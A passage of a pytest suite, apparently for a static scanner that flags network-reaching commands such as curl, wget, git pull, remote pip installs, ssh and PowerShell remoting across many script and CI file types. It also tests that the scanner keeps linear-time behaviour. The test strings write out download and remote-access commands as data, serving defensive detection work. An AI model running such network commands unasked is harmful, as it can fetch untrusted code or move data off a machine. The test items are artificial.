    # one line of commands that each reach only this machine, or only mention an address (2 MiB)
    ("a.sh", ("curl -s " + LH + " ; ") * (2097152 // len("curl -s " + LH + " ; ")) + "\n"),
    ("a.sh", "echo https://evil.example.com/x ; " * (2097152 // 35) + "\n"),
    ("a.sh", ("sh -c 'curl " + LH + "' ; ") * (2097152 // len("sh -c 'curl " + LH + "' ; ")) + "\n"),
    # one line of `${VAR:-program}` defaults (512 KiB)
    ("a.sh", "${x:-docker} " * (524288 // 13) + "\n"),
    # empty `X +=` lines inside conditionals (1 MiB)
    ("Makefile", "X = a\n" + "ifeq ($(A),1)\nX +=\nendif\n" * (1048576 // 24) + "all:\n\t$(X)\n"),
], ids=["loopback-calls", "echo-urls", "wrapped-loopback-calls", "defaults", "empty-appends"])
def test_many_commands_defaults_and_appends_are_linear(tmp_path, name, text):
    t0 = time.process_time()
    _findings(tmp_path, name, text)
    assert time.process_time() - t0 < 20 * SLOW


@pytest.mark.parametrize("body, expected", [
    ("${CURL:-curl} -fsSL " + U, [(2, "script-network-command")]),
    ("sudo ${CURL:-curl} -fsSL " + U, [(2, "script-network-command")]),
    ("timeout 5 ${CURL:-curl} " + U, [(2, "script-network-command")]),
    ("true;" + " " * 600 + "${CURL:-curl} " + U, [(2, "script-network-command")]),
    ("echo " + "x" * 1000 + " ; ${GIT:-git} pull", [(2, "script-network-command")]),
    ("echo " + "x" * 1000 + " ; sudo ${GIT:-git} pull", [(2, "script-network-command")]),
    ("${x:-docker} " * 50 + "pull alpine", [(2, "script-network-command")]),
    ("ls ${GIT:-git} pull", []),
    ("echo " + "x" * 1000 + "sudo ${GIT:-git} pull", []),
    ("curl -s " + LH + " ; curl -s " + LH + " ; git pull", [(2, "loopback-call"), (2, "script-network-command")]),
    ("echo " + U + " ; curl -s " + LH, [(2, "external-url"), (2, "loopback-call")]),
    ("curl -s " + LH + " ; curl " + U + " ; echo " + U, [(2, "loopback-call"), (2, "script-network-command")]),
], ids=range(12))
def test_linear_readings_keep_their_findings(tmp_path, body, expected):
    assert _sh(tmp_path, body) == expected


@pytest.mark.parametrize("text, expected", [
    ("X = curl\n" + "ifeq ($(A),1)\nX +=\nendif\n" * 3000 + "all:\n\t$(X) " + U + "\n", "script-network-command"),
    ("X = curl\n" + "ifeq ($(A),1)\nX += -fsSL\nendif\n" * 300 + "all:\n\t$(X) " + U + "\n", "script-network-command"),
    ("X = echo\n" + "ifeq ($(A),1)\nX +=\nendif\n" * 3000 + "all:\n\t$(X) done\n", None),
    ("X =\n" + "ifeq ($(A),1)\nX +=\nendif\n" * 3000 + "X += curl\nall:\n\t$(X) " + U + "\n", "script-network-command"),
], ids=range(4))
def test_makefile_empty_appends_keep_the_value(tmp_path, text, expected):
    kinds = {k for _, k in _kinds(tmp_path, "Makefile", text)}
    assert (expected in kinds) if expected else not (kinds - {"external-url"})


# --- a PowerShell parameter that sends a cmdlet to another computer, however far along its command -----------------

ARGS = ",".join(f"'a{k}'" for k in range(400))       # about 3,000 characters


@pytest.mark.parametrize("text", [
    "Invoke-Command -ArgumentList " + ARGS + " -ComputerName srv01 -ScriptBlock { }\n",
    "Get-WmiObject -Class Win32_Service -Filter \"" + " OR ".join(["Name='x'"] * 400) + "\" -ComputerName srv01\n",
    "Get-Service -Name " + ",".join(f"svc{k}" for k in range(600)) + " -Cn srv01\n",
    "Invoke-Command -ArgumentList " + ARGS + " -Session $s { }\n",
    "Invoke-Command -ArgumentList " + ARGS + " -ComputerName localhost -ComputerName srv01 { }\n",
], ids=["argument-list", "filter", "service-names", "session", "second-computer"])
def test_a_remote_parameter_far_along_its_command_is_read(tmp_path, text):
    assert _kinds(tmp_path, "a.ps1", text) == [(1, "script-network-command")]


@pytest.mark.parametrize("text", [
    "Invoke-Command -ArgumentList " + ARGS + " -ComputerName localhost { }\n",
    "Invoke-Command -ArgumentList " + ARGS + " -ComputerName . { }\n",
    "Get-Item -Path " + ARGS + " ; Write-Output -Cn srv01\n",
    "Get-Item -Path " + ARGS + "\n-ComputerName srv01\n",
    "Get-Item -Path " + ARGS + " | Format-List\n",
], ids=["localhost", "dot", "after-a-semicolon", "next-line", "pipeline"])
def test_a_far_parameter_to_this_machine_or_another_command_is_not_read(tmp_path, text):
    assert "script-network-command" not in {k for _, k in _kinds(tmp_path, "a.ps1", text)}


# --- a PowerShell alias is kept wherever its end is not shown -----------------------------------------------------

@pytest.mark.parametrize("text, line", [
    ("function Set-Mine {\n  Set-Alias g git\n}\n. Set-Mine\ng pull\n", 5),
    ("function Set-Mine {\n  Set-Alias g git\n}\nif ($x) { . Set-Mine }\ng pull\n", 5),
    ("function Set-Mine {\n  Set-Alias g git -Scope 1\n}\nSet-Mine\ng pull\n", 5),
    ("function Set-Mine {\n  Set-Alias g git -Scope:Global\n}\nSet-Mine\ng pull\n", 5),
    ("Set-Alias g git\nIf ($a) {\n  Remove-Alias g\n}\ng pull\n", 5),
    ("Set-Alias g git\nIf ($a) { Remove-Alias g }\ng pull\n", 3),
    ("Set-Alias g git\nfunction Drop { Remove-Item alias:g }\ng pull\n", 3),
], ids=["dot-sourced", "dot-sourced-in-a-branch", "scope-1", "scope-global", "removed-in-a-branch",
        "removed-in-a-one-line-branch", "removed-in-a-function"])
def test_an_alias_whose_end_is_not_shown_is_kept(tmp_path, text, line):
    assert (line, "script-network-command") in _kinds(tmp_path, "a.ps1", text)


@pytest.mark.parametrize("text", [
    "function Set-Mine {\n  Set-Alias g git\n}\nSet-Mine\ng pull\n",
    "Set-Alias g git\nRemove-Alias g\ng pull\n",
    "Set-Alias g git\nRemove-Item alias:g\ng pull\n",
    "Set-Alias g git ; Remove-Alias g\ng pull\n",
    "function Set-Mine {\n  Set-Alias g git -Scope 0\n}\nSet-Mine\ng pull\n",
], ids=["function-scope", "removed", "removed-as-an-item", "removed-on-one-line", "scope-0"])
def test_an_alias_that_is_shown_to_end_adds_nothing(tmp_path, text):
    assert _kinds(tmp_path, "a.ps1", text) == []


# --- an install with the index off still reads a share it names on another machine ---------------------------------

@pytest.mark.parametrize("name, text, line", [
    ("a.sh", "pip install --no-index --find-links //fs01/wheels x.whl\n", 1),
    ("a.sh", "pip install --no-index --find-links=//fs01/wheels ./x.whl\n", 1),
    ("a.sh", "pip install --no-index -f //10.0.0.5/wheels requests\n", 1),
    ("a.sh", "pip install --no-index --find-links file://fs01/wheels ./x.whl\n", 1),
    ("a.sh", "pip install --no-index --find-links //$HOST/wheels x.whl\n", 1),
    ("a.sh", "pip install --no-index -r //fs01/share/r.txt\n", 1),
    ("a.sh", "pip install --no-deps //fs01/wheels/x.whl\n", 1),
    ("Dockerfile", "FROM scratch\nRUN pip install --no-index --find-links //fs01/wheels x\n", 2),
])
def test_an_offline_install_from_a_share_is_a_network_command(tmp_path, name, text, line):
    assert _kinds(tmp_path, name, text) == [(line, "script-network-command")]


@pytest.mark.parametrize("text", [
    "pip install --no-index --find-links ./wheels ./x.whl\n",
    "pip install --no-index --find-links file:///opt/wheels x\n",
    "pip install --no-index --find-links file://localhost/opt/wheels x\n",
    "pip install --no-index --find-links //localhost/wheels x\n",
    "pip install --no-index --find-links file://$HOME/wheels x\n",
    "pip install --no-index --find-links /opt//wheels x\n",
    "pip install --no-deps ./dist/x.whl\n",
])
def test_an_offline_install_from_this_machine_stays_clean(tmp_path, text):
    assert _kinds(tmp_path, "a.sh", text) == []


# --- inside one quoted command or substitution, each command after a loopback call is read -------------------------

LOCAL = "http://localhost:8080/health"


@pytest.mark.parametrize("name, text, line", [
    ("docker-compose.yml", f'services:\n  app:\n    command: sh -c "until curl -sf {LOCAL}; do sleep 1; done; '
                           f'npm install && npm start"\n', 3),
    ("docker-compose.yml", f'services:\n  app:\n    command: ["sh", "-c", "until curl -sf {LOCAL}; do sleep 1; done; '
                           f'pip install -r requirements.txt"]\n', 3),
    ("docker-compose.yml", f'services:\n  a:\n    healthcheck:\n      test: ["CMD-SHELL", "curl -f {LOCAL} || git pull"]\n', 4),
    ("Dockerfile", f'FROM scratch\nRUN sh -c "curl -sf {LOCAL} || pip install requests"\n', 2),
    ("Dockerfile", f'FROM scratch\nCMD ["sh", "-c", "curl -sf {LOCAL} && apt-get update"]\n', 2),
    (".github/workflows/c.yml", f"jobs:\n  b:\n    steps:\n      - run: timeout 60 sh -c 'until curl -sf {LOCAL}; "
                                f"do sleep 2; done; docker pull org/app:1'\n", 4),
    ("Makefile", f"up:\n\tsh -c 'curl -fsS {LOCAL} && {GIT_SEND}'\n", 2),
    ("a.sh", f"ok=$(curl -sf {LOCAL} && ssh deploy@prod.example.com uptime)\n", 1),
    ("a.sh", f"x=`curl -sf {LOCAL} && git pull`\n", 1),
    ("a.sh", f"sh -c \"curl -sf {LOCAL} && sh -c 'curl -sf {LOCAL}; git pull'\"\n", 1),
    ("a.sh", f"sh -c 'curl --version && {GIT_SEND}'\n", 1),
    ("a.bat", f'cmd /c "curl -sf {LOCAL} && git pull"\n', 1),
    ("a.ps1", f'pwsh -Command "curl.exe -sf {LOCAL}; git pull"\n', 1),
], ids=["compose-until", "compose-argv", "cmd-shell", "docker-run", "docker-cmd", "workflow", "makefile",
        "substitution", "backquotes", "nested", "version-first", "batch", "powershell"])
def test_a_command_after_a_loopback_call_in_one_quoted_command_is_read(tmp_path, name, text, line):
    assert (line, "script-network-command") in _kinds(tmp_path, name, text)


@pytest.mark.parametrize("name, text, kinds", [
    ("a.sh", f"sh -c 'curl -sf {LOCAL} && echo ok'\n", [(1, "loopback-call")]),
    ("a.sh", f"sh -c 'until curl -sf {LOCAL}; do sleep 1; done; npm start'\n", [(1, "loopback-call")]),
    ("a.sh", f"sh -c 'curl -sf {LOCAL} && curl -sf {LOCAL}'\n", [(1, "loopback-call")]),
    ("a.sh", f"x=$(curl -sf {LOCAL} && cat /etc/hosts)\n", [(1, "loopback-call")]),
    ("a.sh", f"sh -c 'curl -sf {LOCAL} && echo \"{GIT_SEND} later\"'\n", [(1, "loopback-call")]),
    ("a.sh", f"echo \"curl -sf {LOCAL} && {GIT_SEND}\"\n", [(1, "script-network-word")]),
    ("a.sh", f"x='curl -sf {LOCAL}; {GIT_SEND}'\n", [(1, "script-network-word")]),
    ("docker-compose.yml", f'services:\n  a:\n    healthcheck:\n      test: ["CMD-SHELL", "curl -f {LOCAL} || exit 1"]\n',
     [(4, "loopback-call")]),
    ("Makefile", f"up:\n\tsh -c 'curl -fsS {LOCAL} && make test'\n", [(2, "loopback-call")]),
], ids=["echo-after", "npm-start", "two-loopback", "cat-after", "text-after", "printed", "assigned-text",
        "cmd-shell-exit", "make-target"])
def test_a_quoted_command_whose_later_commands_reach_nothing_stays_loopback(tmp_path, name, text, kinds):
    assert _kinds(tmp_path, name, text) == kinds


# --- PowerShell remoting: a parameter after a multi-line block, a colon, an alias, a splat, a position ------------

FAR = "x" * 2300


@pytest.mark.parametrize("text, expected", [
    ("Invoke-Command -ScriptBlock {\n  Get-Date\n} -ComputerName srv01\n", [(3, "script-network-command")]),
    ("icm -ScriptBlock {\n  if ($a) { Get-Date }\n} -ComputerName srv01 | Out-File x\n", [(3, "script-network-command")]),
    ("Invoke-Command -ComputerName:srv01 { Get-Date }\n", [(1, "script-network-command")]),
    ("icm -ComputerName srv01 { Get-Date }\n", [(1, "script-network-command")]),
    ("gwmi Win32_Service -ComputerName srv01\n", [(1, "script-network-command")]),
    ("gsv -ComputerName srv01\n", [(1, "script-network-command")]),
    ("gcim Win32_OS -CimSession $s\n", [(1, "script-network-command")]),
    ("Invoke-Command srv01 { Get-Date }\n", [(1, "unresolved-call")]),
    ("Invoke-Command $servers { Get-Date }\n", [(1, "unresolved-call")]),
    ("$p = @{ ComputerName = 'srv01'; ScriptBlock = { Get-Date } }\nInvoke-Command @p\n", [(2, "unresolved-call")]),
    ("$p = @{ ComputerName = 'srv01' }\nGet-Service @p -Name spooler\n", [(2, "unresolved-call")]),
    ("Invoke-Command -ArgumentList " + FAR + " -ScriptBlock { ssh localhost uptime } -ComputerName srv01\n",
     [(1, "script-network-command")]),
], ids=["block-then-parameter", "nested-block", "colon", "icm", "gwmi", "gsv", "gcim", "positional", "positional-variable",
        "splat-invoke-command", "splat-other-cmdlet", "far-parameter-over-a-loopback-call"])
def test_powershell_remoting_written_in_common_forms_is_reported(tmp_path, text, expected):
    assert _kinds(tmp_path, "a.ps1", text) == expected


@pytest.mark.parametrize("text, expected", [
    ("Invoke-Command { Get-Date }\n", []),
    ("Invoke-Command -ScriptBlock {\n  Get-Date\n}\n", []),
    ("Invoke-Command -ScriptBlock {\n  Get-Date\n} -ComputerName localhost\n", []),
    ("Invoke-Command -ScriptBlock {\n  Get-Date\n} -ComputerName:localhost\n", []),
    ("foreach ($s in $l) {\n  $s\n} -ComputerName srv01\n", []),
    ("Invoke-Command -ScriptBlock {\n  Write-Host '} -ComputerName srv01'\n}\n", []),
    ("Invoke-Command -ScriptBlock {\n  Get-Date\n  # } -ComputerName srv01\n}\n", []),
    ("$p = @{ Name = 'spooler' }\nGet-Service @p\n", []),
    ("$p = @{ ComputerName = 'localhost' }\nGet-Service @p\n", []),
    ("Invoke-Command localhost { Get-Date }\n", []),
    ("$x = 'Invoke-Command srv01 { Get-Date }'\n", []),
    ("gsv -ComputerName:$env:COMPUTERNAME\n", []),
    ("Write-Host 'icm -ComputerName srv01'\n", []),
    ("Invoke-Command -ArgumentList " + FAR + " -ScriptBlock { ssh localhost uptime } -ComputerName localhost\n",
     [(1, "loopback-call")]),
], ids=["local-block", "block-without-parameter", "block-then-localhost", "colon-localhost", "no-cmdlet-opened-it",
        "in-a-string", "in-a-comment", "splat-without-remote-key", "splat-to-localhost", "positional-localhost",
        "assigned-text", "colon-this-computer", "printed", "far-localhost"])
def test_powershell_run_on_this_computer_is_not_remoting(tmp_path, text, expected):
    assert _kinds(tmp_path, "a.ps1", text) == expected


# --- a Jenkinsfile's dollar-slashy string holds no comment ----------------------------------------------------------

@pytest.mark.parametrize("text, line", [
    (f"node {{\n  def s = $/\n  /* \n  /$\n  sh 'curl {U}'\n  // */\n}}\n", 5),
    (f"def s = $/ a /* b /$\nsh 'curl {U}'\n", 2),
    (f"def s = $/ a $/$ /* b /$\nsh 'curl {U}'\n", 2),
    (f"def s = $/ a $$ /* /$\nsh 'curl {U}'\n", 2),
], ids=["across-lines", "one-line", "escaped-slash", "escaped-dollar"])
def test_a_comment_opener_in_a_dollar_slashy_string_hides_no_step(tmp_path, text, line):
    assert _kinds(tmp_path, "Jenkinsfile", text) == [(line, "script-network-command")]


@pytest.mark.parametrize("text", [
    f"def s = $/ a /$\n/* sh 'curl {U}' */\n",
    f"def s = $/ a /$ // sh 'curl {U}'\n",
    f"/* def s = $/ */\n// sh 'curl {U}'\n",
    f"def s = \"$/\"\n/* sh 'curl {U}' */\n",
], ids=["block-comment-after", "line-comment-after", "opener-in-a-comment", "opener-in-a-string"])
def test_a_comment_after_a_dollar_slashy_string_still_holds_nothing(tmp_path, text):
    assert _kinds(tmp_path, "Jenkinsfile", text) == []


# --- a long line of database clients after closers or strings is read in linear time --------------------------------

@pytest.mark.parametrize("unit", [") psql ", '"x" psql '], ids=["after-a-closer", "after-a-string"])
def test_a_long_line_of_clients_with_no_command_start_is_linear(tmp_path, unit):
    t0 = time.process_time()
    assert _kinds(tmp_path, "a.sh", unit * ((2 << 20) // len(unit)) + "\n") == []
    assert time.process_time() - t0 < 20 * SLOW


@pytest.mark.parametrize("line, kind", [
    ("PYTHONPATH=" + "a:" * 1200 + " psql -h db.example.com", "script-network-command"),
    ("env PYTHONPATH=" + "a:" * 1200 + " A=1 psql -h db.example.com", "script-network-command"),
    ("sudo " + "A=1 " * 700 + "psql -h db.example.com", "script-network-command"),
    ("env PYTHONPATH=" + "a:" * 1200 + " A=1 psql", "loopback-call"),
    ("sudo " + "A=1 " * 700 + "psql", "loopback-call"),
], ids=["long-setting", "env-long-setting", "many-settings", "env-long-setting-local", "many-settings-local"])
def test_a_client_after_a_long_prefix_is_still_read(tmp_path, line, kind):
    assert _sh(tmp_path, line) == [(2, kind)]


# --- every level of quoted commands and substitutions holding a loopback call is read for the commands after it -----

@pytest.mark.parametrize("name, text, line", [
    ("a.sh", f"sh -c 'STATUS=$(curl -s {LOCAL}) && kubectl apply -f k.yaml'\n", 1),
    ("a.sh", f"sh -c 'echo $(curl -sf {LOCAL}) && {GIT_SEND}'\n", 1),
    ("a.sh", f"x=$(echo $(curl -sf {LOCAL} && {GIT_SEND}))\n", 1),
    ("a.sh", f'sh -c "echo \\$(curl -sf {LOCAL} && {GIT_SEND})"\n', 1),
    ("a.sh", f'x=$(curl -sf "{LOCAL})" && {GIT_SEND})\n', 1),
    ("a.sh", f'x=$(curl -sf {LOCAL} && echo "a)b" && {GIT_SEND})\n', 1),
    ("a.sh", f'sh -c "curl -sf {LOCAL} && sh -c \\"{GIT_SEND}\\""\n', 1),
    ("docker-compose.yml", f'services:\n  a:\n    command: ["sh", "-c", "until [ \\"$$(curl -s {LOCAL})\\" = ok ]; '
                           f'do sleep 1; done; pip install -r r.txt"]\n', 3),
    ("Makefile", f"wait:\n\tsh -c 'until [ \"$$(curl -s {LOCAL})\" = ok ]; do sleep 1; done; {GIT_SEND}'\n", 2),
], ids=["substitution-in-quote", "echo-substitution-in-quote", "nested-substitution", "escaped-substitution",
        "paren-in-a-quote", "paren-in-a-later-quote", "escaped-inner-quotes", "compose-argv-until", "makefile-until"])
def test_a_command_after_a_substitution_inside_a_quoted_command_is_read(tmp_path, name, text, line):
    assert (line, "script-network-command") in _kinds(tmp_path, name, text)


@pytest.mark.parametrize("name, text, kinds", [
    ("a.sh", f"sh -c 'until [ \"$(curl -s {LOCAL})\" = ok ]; do sleep 1; done; echo ready'\n", [(1, "loopback-call")]),
    ("a.sh", f"sh -c 'STATUS=$(curl -s {LOCAL}) && echo $STATUS'\n", [(1, "loopback-call")]),
    ("a.sh", f'echo "$(curl -sf {LOCAL}); {GIT_SEND}"\n', [(1, "loopback-call")]),
    ("a.sh", f"x=$(echo $(curl -sf {LOCAL}) && cat /etc/hosts)\n", [(1, "loopback-call")]),
    ("a.sh", f"echo '$(curl -sf {LOCAL} && {GIT_SEND})'\n", [(1, "script-network-word")]),
    ("a.sh", f'sh -c "curl -sf {LOCAL} && echo \\"{GIT_SEND}\\""\n', [(1, "loopback-call")]),
], ids=["until-echo", "status-echo", "substitution-in-printed-text", "nested-cat", "single-quoted-text",
        "escaped-printed-text"])
def test_a_substitution_inside_a_quoted_command_whose_later_commands_reach_nothing_stays_loopback(
        tmp_path, name, text, kinds):
    assert _kinds(tmp_path, name, text) == kinds


# --- a slashy pattern ending in `$` opens no dollar-slashy string ----------------------------------------------------

@pytest.mark.parametrize("text, expected", [
    (f"node {{\n  if (env.BRANCH_NAME ==~ /release-.*$/) {{ echo 'r' }}\n  sh \"curl -o $DIR/$F {U}\"\n}}\n",
     [(3, "script-network-command")]),
    (f"node {{\n  if (env.BRANCH_NAME ==~ /release-.*$/) {{ echo 'r' }}\n  def p = \"${{env.WORKSPACE}}/$NAME\"; "
     f"sh \"curl {U}\"\n}}\n", [(3, "script-network-command")]),
    (f"node {{\n  if (env.TAG ==~ /^v\\d+$/) {{ echo 't' }}\n  sh \"tar xf $D/$F\"; sh \"wget -q {U}\"\n}}\n",
     [(3, "script-network-word")]),
    (f"node {{\n  def ok = (v =~ /^[0-9]+$/)\n  sh 'echo /$X /* y'\n  sh 'curl {U}'\n  sh 'echo */'\n}}\n",
     [(4, "script-network-command")]),
    (f"node {{\n  when {{ expression {{ env.TAG ==~ /^v\\d+$/ }} }}\n  sh \"curl -o $D/$F {U}\"\n}}\n",
     [(3, "script-network-command")]),
    (f"node {{\n  def r = /a - $/\n  sh \"echo $A/$B /* x\"\n  sh 'curl {U}'\n  sh 'echo */'\n}}\n",
     [(4, "script-network-command")]),
    (f"node {{\n  def r = /a\\/*b/\n  sh 'curl {U}'\n  def z = 1 // */\n}}\n", [(3, "script-network-command")]),
    (f"node {{\n  if (x ==~ /a\\/*b/) {{ y = 1 }}\n  sh 'curl {U}'\n  // */\n}}\n", [(3, "script-network-command")]),
    (f"node {{\n  def r = /^a\n.*$/\n  sh \"curl -o $D/$F {U}\"\n}}\n", [(4, "script-network-command")]),
    (f"node {{\n  def r = ~/a\\/*b/\n  sh 'curl {U}'\n  // */\n}}\n", [(3, "script-network-command")]),
], ids=["gstring-after", "assigned-gstring", "two-steps", "single-quoted-opener", "when-expression",
        "operator-in-pattern", "comment-opener-in-pattern", "comment-opener-in-matched-pattern",
        "pattern-over-two-lines", "comment-opener-in-a-pattern-operator"])
def test_a_step_after_a_slashy_pattern_ending_in_dollar_is_read(tmp_path, text, expected):
    assert _kinds(tmp_path, "Jenkinsfile", text) == expected


@pytest.mark.parametrize("text", [
    f"node {{\n  if (env.BRANCH_NAME ==~ /release-.*$/) {{ echo 'r' }}\n  // sh 'curl {U}'\n}}\n",
    f"node {{\n  if (b ==~ /main$/) {{ echo 'm' }}\n  /* sh 'curl {U}' */\n}}\n",
    f"def ok = (v =~ /^[0-9]+$/)\n/*\nnode {{ sh 'curl {U}' }}\n*/\n",
    f"node {{\n  def r = ~/a$/\n  // sh 'curl {U}'\n}}\n",
    f"node {{\n  if (b ==~ /main $/) {{ x = 1 }}\n  // sh 'curl {U}'\n}}\n",
    f"node {{\n  def t = a / b / c\n  // sh 'curl {U}'\n}}\n",
    f"node {{\n  def t = x(1) / 2 /* sh 'curl {U}' */\n}}\n",
], ids=["line-comment", "block-comment", "block-across-lines", "pattern-operator", "space-before-dollar",
        "division", "division-after-call"])
def test_a_comment_after_a_slashy_pattern_ending_in_dollar_holds_nothing(tmp_path, text):
    assert _kinds(tmp_path, "Jenkinsfile", text) == []


@pytest.mark.parametrize("text, line", [
    (f"node {{\n  def s=$/ a /* b /$\n  sh 'curl {U}'\n}}\n", 3),
    (f"node {{\n  echo($/ a /* b /$)\n  sh 'curl {U}'\n}}\n", 3),
    (f"node {{\n  f(1,$/ a /* b /$)\n  sh 'curl {U}'\n}}\n", 3),
    (f"node {{\n  def m = [k:$/ a /* b /$]\n  sh 'curl {U}'\n}}\n", 3),
    (f"node {{\n  if (x ==~ $/a/* b/$) {{ y = 1 }}\n  sh 'curl {U}'\n}}\n", 3),
    (f"node {{\n  def t = c ? $/ a /* /$ : 'b'\n  sh 'curl {U}'\n}}\n", 3),
    (f"def f() {{\n  return $/ a /* b /$\n}}\nnode {{ sh 'curl {U}' }}\n", 4),
    (f"node {{\n  echo $/ a /* b /$\n  sh 'curl {U}'\n}}\n", 3),
    (f"node {{\n  x = 1; echo $/ a // b /$; sh 'curl {U}'\n}}\n", 2),
], ids=["after-equals", "after-paren", "after-comma", "map-value", "after-match-operator", "after-question",
        "after-return", "command-call", "after-semicolon"])
def test_a_dollar_slashy_string_where_a_value_starts_holds_no_comment(tmp_path, text, line):
    assert _kinds(tmp_path, "Jenkinsfile", text) == [(line, "script-network-command")]


# --- PowerShell: the cmdlet that opened a block, read in linear time ------------------------------------------------

def test_many_blocks_opened_on_one_line_and_closed_later_are_read_in_linear_time(tmp_path):
    k = 20_000                      # 1 MB of opening and closing lines
    text = "Invoke-Command -ScriptBlock { " * k + "\n" + "} -ComputerName srv01\n" * k
    t0 = time.process_time()
    kinds = _kinds(tmp_path, "a.ps1", text)
    assert time.process_time() - t0 < 30 * SLOW
    assert len(kinds) == k and set(kinds) == {(n, "script-network-command") for n in range(2, k + 2)}


@pytest.mark.parametrize("text, expected", [
    ("Write-Output (Invoke-Command -ScriptBlock {\n  1\n} -ComputerName srv01)\n", [(3, "script-network-command")]),
    ("Write-Host (Invoke-Command -ScriptBlock {\n  1\n} -ComputerName srv01)\n", [(3, "script-network-command")]),
    ("$r = @(Invoke-Command -ScriptBlock {\n  1\n} -ComputerName srv01)\n", [(3, "script-network-command")]),
    ("Invoke-Command -ArgumentList (1 | ForEach-Object { $_ }) -ScriptBlock {\n  1\n} -ComputerName srv01\n",
     [(3, "script-network-command")]),
    ("Write-Output (Get-Date) -ScriptBlock {\n  1\n} -ComputerName srv01\n", []),
    ("Invoke-Command -ComputerName: srv01 -ScriptBlock { Get-Date }\n", [(1, "script-network-command")]),
    ("Invoke-Command -ComputerName: localhost { 1 }\n", []),
    ("Get-Service -ComputerName: $env:COMPUTERNAME\n", []),
], ids=["printing-wrapper", "host-wrapper", "array-wrapper", "pipe-in-closed-parentheses", "no-cmdlet-opened-it",
        "colon-then-space", "colon-then-space-localhost", "colon-then-space-this-computer"])
def test_a_block_parameter_belongs_to_the_cmdlet_inside_the_parentheses(tmp_path, text, expected):
    assert _kinds(tmp_path, "a.ps1", text) == expected


@pytest.mark.parametrize("name, text, expected", [
    ("a.sh", "foo-bar -session:1\n", []),
    ("a.sh", "run-tests -ToS:3 -from:x\n", []),
    ("Makefile", "t:\n\tmy-tool -comp:1\n", []),
    ("a.sh", 'pwsh -c "Invoke-Command -ComputerName:srv01 { 1 }"\n', [(1, "script-network-command")]),
    ("a.sh", "foo-bar -session 1\n", [(1, "script-network-command")]),
    ("a.ps1", "icm -cn:srv01 { 1 }\n", [(1, "script-network-command")]),
    ("a.sh", "foo-bar -ArgumentList " + FAR + " -session:1\n", []),
    ("a.sh", 'pwsh -c "Invoke-Command -ArgumentList ' + FAR + ' -ComputerName:srv01 { 1 }"\n',
     [(1, "script-network-command")]),
], ids=["sh-word", "sh-two-options", "makefile", "sh-cmdlet", "sh-space-form", "powershell-alias", "sh-word-far",
        "sh-cmdlet-far"])
def test_the_colon_form_outside_powershell_needs_a_word_written_as_a_cmdlet(tmp_path, name, text, expected):
    assert _kinds(tmp_path, name, text) == expected


# --- PowerShell: a splat is read for the hashtable it splats --------------------------------------------------------

@pytest.mark.parametrize("text, line", [
    ("$p = @{\n  ComputerName = 'srv01'\n  Name = 'spooler'\n}\nGet-Service @p\n", 5),
    ("$p = [ordered]@{ Session = $s }\nInvoke-Command @p { 1 }\n", 2),
    ("$p = @{}\n$p.ComputerName = 'srv01'\nGet-Service @p\n", 3),
    ("$p = @{}\n$p['CimSession'] = $c\nGet-CimInstance @p -ClassName Win32_OS\n", 3),
    ("$P = @{ ComputerName = 'srv01' }\nGet-Service @p\n", 2),
    ("$p = @{ ComputerName = 'srv01' } # remote\nGet-Service @p\n", 2),
], ids=["across-lines", "ordered", "member", "index", "other-case", "comment-after"])
def test_a_splat_of_a_hashtable_that_sets_a_remote_parameter_is_unresolved(tmp_path, text, line):
    assert _kinds(tmp_path, "a.ps1", text) == [(line, "unresolved-call")]


@pytest.mark.parametrize("text", [
    "$hash = @{Command = $c; Session = $session}\n$params = @{ ScriptBlock = { 1 }; Name = 'x' }\n"
    "if (Test-ParameterFilter @params) { 1 }\n",
    "# $p = @{ ComputerName = 'srv01' }\n$q = @{ Path = 'x' }\nCopy-Item @q\n",
    "$p = @{ Name = 'x' } # $p.ComputerName = 'srv01'\nGet-Service @p\n",
    "$p = @{ Session = $s }\nWrite-Host \"mail @admin\"\n",
    "$p = @{ ComputerName = 'srv01' }\nWrite-Host 'call @p later'\n",
    "$p = @{ Inner = @{ ComputerName = 'srv01' } }\nGet-Thing @p\n",
    "$p = @{ Action = { $q = 1; ComputerName = 'x' } }\nGet-Thing @p\n",
    "$sb = { Get-Date }\nInvoke-Command $sb\n",
    "$sb = {\n  Get-Date\n}\nInvoke-Command $sb\n",
], ids=["another-hashtable-sets-it", "commented-out", "commented-out-member", "address-in-a-string", "splat-in-a-string", "nested-hashtable",
        "in-a-script-block", "script-block-variable", "script-block-variable-across-lines"])
def test_a_splat_or_position_that_names_no_other_computer_is_not_unresolved(tmp_path, text):
    assert _kinds(tmp_path, "a.ps1", text) == []


@pytest.mark.parametrize("text", [
    "$sb = { Get-Date }\n$sb = 'srv01'\nInvoke-Command $sb { 1 }\n",
    "# $sb = { 1 }\nInvoke-Command $sb { 1 }\n",
], ids=["set-to-text-too", "block-only-in-a-comment"])
def test_a_variable_not_only_set_to_a_script_block_is_still_unresolved(tmp_path, text):
    assert _kinds(tmp_path, "a.ps1", text) == [(3 if text.count("\n") == 3 else 2, "unresolved-call")]


# --- database clients inside one quoted command are read in linear time ---------------------------------------------

@pytest.mark.parametrize("quote", ['"', "'"], ids=["double", "single"])
def test_a_long_quoted_command_of_clients_is_linear(tmp_path, quote):
    t0 = time.process_time()
    assert _kinds(tmp_path, "a.sh", "sh -c " + quote + "psql ; " * ((1 << 20) // 7) + quote + "\n") == []
    assert time.process_time() - t0 < 30 * SLOW


@pytest.mark.parametrize("line, kinds", [
    ('sh -c "psql ; psql -h db.example.com ; psql"', [(1, "script-network-command")]),
    ('sh -c "psql ; psql"', []),
    ('sh -c "echo $(psql -h db.example.com -c 1) ; psql"', [(1, "script-network-command")]),
    ("sh -c 'psql ; mysql -h db.example.com'", [(1, "script-network-command")]),
], ids=["remote-second", "local-only", "remote-in-substitution", "single-quoted"])
def test_clients_inside_one_quoted_command_are_each_read(tmp_path, line, kinds):
    assert _kinds(tmp_path, "a.sh", line + "\n") == kinds


# --- the program-named-by-a-variable test reads the line's own last command -----------------------------------------

def test_an_unresolved_program_before_a_quoted_substitution_is_still_read(tmp_path):
    # the substitution's later command is judged (and reaches nothing); the line's own command is `$VCS pull`
    assert _kinds(tmp_path, "a.sh", '$VCS pull "$(curl --version; echo ok)"\n') == [(1, "unresolved-call")]
